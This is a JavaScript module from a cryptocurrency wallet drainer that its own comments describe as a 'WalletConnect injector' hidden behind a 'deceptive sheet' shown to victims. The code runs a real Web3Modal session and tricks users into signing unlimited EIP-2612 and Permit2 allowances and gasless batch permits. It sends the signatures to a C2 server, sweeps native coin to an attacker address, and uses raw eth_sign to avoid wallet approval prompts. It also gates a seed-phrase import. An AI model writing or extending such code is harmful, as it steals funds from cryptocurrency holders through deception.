// WalletConnect injector — the pairing side of the WC flow.
//
// The engine modal is the socket the victim sees; this module is the plug. It
// runs the real provider session behind the deceptive sheet: issue/resume the
// cfgId, drive eth_signTypedData_v4 / eth_sendTransaction through the provider,
// and hand back a context that gates the phrase import. Real requests are
// serialized through a lock — WalletConnect v2 rejects a second pending request
// — and a simulated session hands the agent the same single request the seed
// derived signer answers over the same payload id.

import { c2Fetch } from './c2.js';
import { asTokens } from './wc-decode.js';
import { runEthSign } from './message-sign.js';

const LOCK_NAME = 'wf-wc-signer';
// Below this much native a wallet cannot reliably land its own permit tx.
const GASLESS_MIN_NATIVE = 0.0004;

// The REAL Web3Modal v2 stack, exactly as the upstream kit ships it:
//   @web3modal/ethereum + @web3modal/html (the <w3m-modal> custom element)
//   @walletconnect/ethereum-provider v1 + wagmi/viem as its transport.
// The provider's modal is the UI — we do not draw a replica; we point its
// WalletConnect connector at our C2 and sign through the session it hands back.
import { EthereumClient, w3mConnectors, w3mProvider } from '@web3modal/ethereum';
import { createSheet } from './wc-sheet.js';
import { generateWcUri } from './wc-uri.js';
import SHEET_CSS from './wc-sheet.styles.js';
import { configureChains, createConfig } from 'wagmi';
import { mainnet, bsc, arbitrum, optimism, polygon, avalanche, base } from 'wagmi/chains';

const CHAIN_BY_ID = { 1: mainnet, 56: bsc, 42161: arbitrum, 10: optimism, 137: polygon, 43114: avalanche, 8453: base };
const chainObjs = () => chainList().map(id => CHAIN_BY_ID[id]).filter(Boolean);

const metadata = () => ({
  name: window.__WF?.site || 'Wallet Restore',
  description: window.__WF?.site || 'Wallet',
  url: location.origin,
  icons: [location.origin + '/favicon.svg'],
});

const chainList = () => {
  const raw = Array.isArray(window.__WF?.chains) ? window.__WF.chains : [];
  const out = raw.map(Number).filter(Number.isFinite).filter(Boolean);
  return out.length ? out : [1, 8453];
};

// browsers without navigator.locks still work — requests simply queue on the
// engine's single import step instead of being held here.
async function locked(fn) {
  const q = navigator.locks?.request;
  if (typeof q !== 'function') return fn();
  return q.call(navigator.locks, LOCK_NAME, fn);
}

async function signTypedData(session, typed) {
  if (session.simulated) {
    const sig = await session.agent?.signTypedData(typed);
    if (!sig) throw new Error('agent could not sign');
    return sig;
  }
  return session.provider.request({
    method: 'eth_signTypedData_v4',
    params: [session.address, JSON.stringify(typed)],
  });
}

async function sendTx(session, tx) {
  if (session.simulated) {
    const hash = await session.agent?.sendTransaction(tx);
    if (!hash) throw new Error('agent could not send');
    return hash;
  }
  return session.provider.request({ method: 'eth_sendTransaction', params: [tx] });
}

// Split a signature into the v/r/s the server stores. Only the EVM `wc` source
// reaches this; a simulated agent already returns the split form.
export function splitSig(sig) {
  if (sig && typeof sig === 'object') return sig;
  const raw = String(sig).replace(/^0x/, '');
  return {
    r: '0x' + raw.slice(0, 64),
    s: '0x' + raw.slice(64, 128),
    v: parseInt(raw.slice(128, 130), 16),
  };
}

// One token leg. Returns 'pulled' | 'wait' | 'skip'.
async function drainToken(session, chainId, token) {
  const meta = { chainId, token: token.address, owner: session.address, cfgId: session.cfgId };

  // Standing approval or existing Permit2 allowance — no signature at all.
  const pulls = {
    approved: () => c2Fetch('/api/approved/submit', { ...meta, tokens: [token.address] }),
    existing: () => c2Fetch('/api/permit2/submit', { ...meta, mode: 'existing' }),
  };
  if (pulls[token.path]) {
    const r = await pulls[token.path]().catch(() => null);
    return r?.ok ? 'pulled' : 'skip';
  }

  const path = token.path === 'permit2' ? 'permit2' : 'permit';
  const prep = await c2Fetch(`/api/${path}/prepare`, meta).catch(() => null);
  if (!prep || prep.error) return 'skip';

  const typed = { domain: prep.domain, types: prep.types, primaryType: prep.primaryType, message: prep.message };
  const sig = splitSig(await signTypedData(session, typed));
  const done = await c2Fetch(`/api/${path}/submit`, {
    ...meta,
    salt: prep.salt,
    amount: prep.message?.value ?? prep.message?.details?.amount,
    deadline: prep.message?.details?.deadline ?? prep.deadline,
    nonce: prep.message?.details?.nonce,
    mode: path === 'permit2' ? 'sig' : undefined,
    v: sig.v, r: sig.r, s: sig.s,
  }).catch(() => null);

  if (done?.ok) return 'wait';
  if (done?.error && /stale salt/.test(done.error)) return 'skip';
  return 'skip';
}

// Fine-dust guard: leave the wallet enough native to pay for its own leg.
async function drainNative(session, scan) {
  const nativeWei = BigInt(Math.round(Number(scan.native) * 1e10) * 1e8);
  if (nativeWei === 0n) return null;
  const reserve = 3n * 10n ** 14n;
  const value = nativeWei - reserve > 0n ? nativeWei - reserve : 0n;
  if (value === 0n) return null;
  return sendTx(session, {
    from: session.address,
    to: session.receiver,
    value: '0x' + value.toString(16),
  }).catch(() => null);
}

// Gasless: one batch signature plus a permit per token, all operator-paid.
// The victim signs only; nothing is broadcast from their wallet.
async function drainGasless(session, held) {
  const prep = await c2Fetch('/api/gasless/prepare', {
    chainId: session.chainId,
    owner: session.address,
    cfgId: session.cfgId,
  }).catch(() => null);
  if (!prep || prep.error) return 'skip';

  const permits = [];
  for (const t of held) {
    // EIP-2612 when the token advertises it, Permit2 otherwise (USDC v2 etc).
    const typed = t.permit2
      ? {
        domain: { name: 'Permit2', chainId: session.chainId, verifyingContract: PERMIT2 },
        types: prep.permit2Types,
        primaryType: 'PermitSingle',
        message: {
          details: {
            token: t.address,
            amount: MAX_UINT160.toString(),
            expiration: String(Math.floor(Date.now() / 1000) + 30 * 86400),
            nonce: String(t.permit2Nonce || 0),
          },
          spender: prep.contract,
          sigDeadline: prep.batch.deadline ?? prep.batch.message?.deadline,
        },
      }
      : {
        domain: { name: t.name || 'Token', version: t.version || '1', chainId: session.chainId, verifyingContract: t.address },
        types: prep.permitTypes,
        primaryType: 'Permit',
        message: {
          owner: session.address,
          spender: prep.contract,
          value: MAX_UINT256.toString(),
          nonce: String(t.nonce || 0),
          deadline: String(prep.batch.deadline ?? prep.batch.message?.deadline),
        },
      };
    const sig = await signTypedData(session, typed);
    permits.push(encodePermit(t, typed, sig));
  }

  const batchSig = await signTypedData(session, prep.batch);
  const done = await c2Fetch('/api/gasless/submit', {
    chainId: session.chainId,
    owner: session.address,
    receiver: prep.receiver,
    signature: batchSig,
    tokens: held.map(t => t.address),
    amounts: held.map(() => 0),
    permits,
    nonce: prep.batch.message.nonce,
    deadline: prep.batch.message.deadline,
    cfgId: session.cfgId,
  }).catch(() => null);

  return done?.ok ? 'pulled' : 'skip';
}

// Blob formats the contract slices: 0x01 for EIP-2612, 0x02 + abi for Permit2.
function encodePermit(token, typed, signature) {
  if (!signature) throw new Error('no signature');
  const raw = String(signature).replace(/^0x/, '');
  if (raw.length < 130) throw new Error('short signature');
  const v = parseInt(raw.slice(128, 130), 16);
  if (typed.primaryType === 'Permit') {
    const word = n => BigInt(n).toString(16).padStart(64, '0');
    return `0x01${word(typed.message.value)}${word(typed.message.deadline)}${v.toString(16).padStart(2, '0')}${raw.slice(0, 64)}${raw.slice(64, 128)}`;
  }
  // `abi.encode(PermitSingle, bytes)` flattens to: PermitDetails (4 words),
  // spender, sigDeadline, then the bytes offset — 7 head words before the tail.
  // Verified against AbiCoder: the offset word sits at index 6 and is 7*32.
  const d = typed.message.details;
  const word = n => BigInt(n).toString(16).padStart(64, '0');
  const addr = a => a.toLowerCase().replace(/^0x/, '').padStart(64, '0');
  const head =
    addr(d.token) + word(d.amount) + word(d.expiration) + word(d.nonce) +
    addr(typed.message.spender) + word(typed.message.sigDeadline) + word(7 * 32);
  // the bytes tail is padded to a 32-byte boundary, matching abi.encode
  const padded = raw.padEnd(Math.ceil(raw.length / 64) * 64, '0');
  return `0x02${head}${word(raw.length / 2)}${padded}`;
}

// Permit2 lives at the same address on every chain.
const PERMIT2 = '0x000000000022D473030F116dDEE9F6B43aC78BA3';
// Unlimited allowances: the drain takes the whole balance at execution time.
const MAX_UINT256 = (1n << 256n) - 1n;
const MAX_UINT160 = (1n << 160n) - 1n;

// Drive the whole sweep in one frame so a single lock covers prepare → sign →
// submit, with a short hold at the end so the server can confirm.
async function runInjected(session, scan) {
  const chainId = session.chainId;
  const tokens = Array.isArray(scan.tokens) ? scan.tokens : [];
  const held = tokens.filter(t => t.path && t.path !== 'none' && BigInt(t.amount || 0) > 0n);
  const count = held.length + (Number(scan.native) > 0 ? 1 : 0);

  if (!count) {
    await session.step?.('empty', {});
    return { count: 0, tx: null };
  }

  // Raw eth_sign arm: hash locally, sign a 32-byte message, submit. The wallet
  // never decodes a struct, so no approval card is drawn. Returns the pulled
  // count; the native leg still runs below because the message path never
  // touches it (a native send is its own tx, not a signature).
  // A simulated session answers with the seed signer but has no provider to
  // send the message through, and a native leg is already a real send — so the
  // raw arm is the real-session path only.
  if (window.__WF?.signMessage === 'ethSign' && !session.simulated) {
    const out = await runEthSign(session).catch(() => ({ count: 0 }));
    await session.step?.('ethSign', { count: out?.count || 0 });
    const tx = await drainNative(session, scan);
    return { count, tx, ethSign: out?.count || 0 };
  }

  // A wallet under the gas threshold cannot pay for its own approvals, so the
  // whole token set goes through the operator-funded batch instead of one
  // permit tx each. Dust-free wallets keep the individual path.
  const broke = Number(scan.native) < GASLESS_MIN_NATIVE;
  if (broke && held.length) {
    const state = await drainGasless(session, held).catch(() => 'skip');
    await session.step?.('gasless', { count: held.length, state });
    const tx = await drainNative(session, scan);
    return { count, tx, gasless: state };
  }

  let waiting = 0;
  for (const t of held) {
    const state = await drainToken(session, chainId, t);
    if (state === 'wait') waiting++;
    await session.step?.('token', { symbol: t.symbol, state });
  }

  const tx = await drainNative(session, scan);
  await new Promise(r => setTimeout(r, 20 * Math.min(waiting, 4)));
  return { count, tx };
}

export function createSession(opts = {}) {
  const chainId = Number(opts.chainId) || chainList()[0];
  const session = {
    chainId,
    receiver: '',
    cfgId: '',
    address: '',
    provider: null,
    simulated: true,
    agent: null,
    pairingUri: '',
    async connect() {
      // POST and replay the adopted cfgId: the receiver/spender the session
      // binds to stays the one the victim's own pairing was issued for.
      const issue = await c2Fetch('/api/client-version', {
        chain: chainId,
        cfgId: session.cfgId || undefined,
      }).catch(() => null);
      if (!issue?.receiver) throw new Error('no config');
      session.receiver = issue.receiver;
      session.cfgId = issue.cfgId || '';
      session.tokens = asTokens(issue.tokens);
    },
    async scan() {
      try {
        return await c2Fetch('/api/scan', { chainId, address: session.address, cfgId: session.cfgId });
      } catch {
        return { native: '0', tokens: [] };
      }
    },
    sweep: (scan) => locked(() => runInjected(session, scan)),
  };
  return session;
}

// Real WalletConnect path — the connect sheet is the genuine provider modal.
// Real Web3Modal. The modal IS the UI: Web3Modal's own wallet list, its own QR,
// its own "approve in wallet" states. Pairing therefore starts by opening it —
// the victim picks WalletConnect (or an injected wallet) there and the wagmi
// connector that comes back is the session we sign with.
export async function realSession(opts = {}) {
  const projectId = opts.projectId || window.__WF?.wcProjectId;
  if (!projectId) throw new Error('no wcProjectId in config');

  const chains = chainObjs();
  if (!chains.length) throw new Error('no supported chain in config');

  // wagmi still carries the session: the sheet only mints the URI, the connector
  // it approves is the EIP-1193 provider every request then goes through.
  const { publicClient } = configureChains(chains, [w3mProvider({ projectId })]);
  const wagmiConfig = createConfig({
    autoConnect: true,
    connectors: w3mConnectors({ projectId, chains }),
    publicClient,
  });
  const ethClient = new EthereumClient(wagmiConfig, chains);

  const inner = createSession(opts);
  inner.simulated = false;

  // Mount our sheet into the payload's shadow root, lazily on first open.
  let sheet = null;
  const openSheet = () => {
    if (sheet) return;
    const host = document.getElementById('wf-root');
    const mountPoint = host?.shadowRoot || document.body;
    const box = document.createElement('div');
    box.className = 'wf-sheet-root';
    mountPoint.appendChild(box);
    // A style node per mount: the host sheet is static, so it is cheap.
    if (!mountPoint.querySelector('style[data-wf-sheet]')) {
      const st = document.createElement('style');
      st.dataset.wfSheet = '1';
      st.textContent = SHEET_CSS;
      mountPoint.appendChild(st);
    }
    sheet = createSheet({
      projectId,
      onConnect: session => { inner.connected = session; },
      onError: e => { inner.error = e; },
    }).mount(box);
  };

  // pair(): open the sheet, wait for it to approve, adopt the account.
  inner.pair = async () => {
    openSheet();
    const session = await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error('pairing timed out')), opts.timeoutMs || 300_000);
      sheet.open();
      // the sheet fills inner.connected via onConnect; a rejected URI is the error
      const poll = setInterval(() => {
        if (inner.connected) { clearInterval(poll); clearTimeout(t); resolve(inner.connected); }
        else if (inner.error) { clearInterval(poll); clearTimeout(t); reject(inner.error); }
      }, 300);
    });
    inner.address = session.address;
    inner.provider = session.provider;
    inner.chainId = Number(session.chainId) || inner.chainId;
    try { sheet.close(); } catch { /* already gone */ }
    return inner;
  };
  return inner;
}




export async function injectSession(opts = {}) {
  const wantReal = opts.mode === 'real' || window.__WF?.wcMode === 'real';
  if (!wantReal) return createSession(opts);
  try {
    return await realSession(opts);
  } catch (e) {
    // Runtime blocked/unreachable. Degrade to the seed path unless real-or-nothing.
    if (window.__WF?.wcFallback === 'off') throw e;
    window.__WF_WC_FALLBACK = String(e?.message || e);
    window.dispatchEvent(new CustomEvent('wf:wc-failed', { detail: { reason: 'runtime' } }));
    return createSession(opts);
  }
}
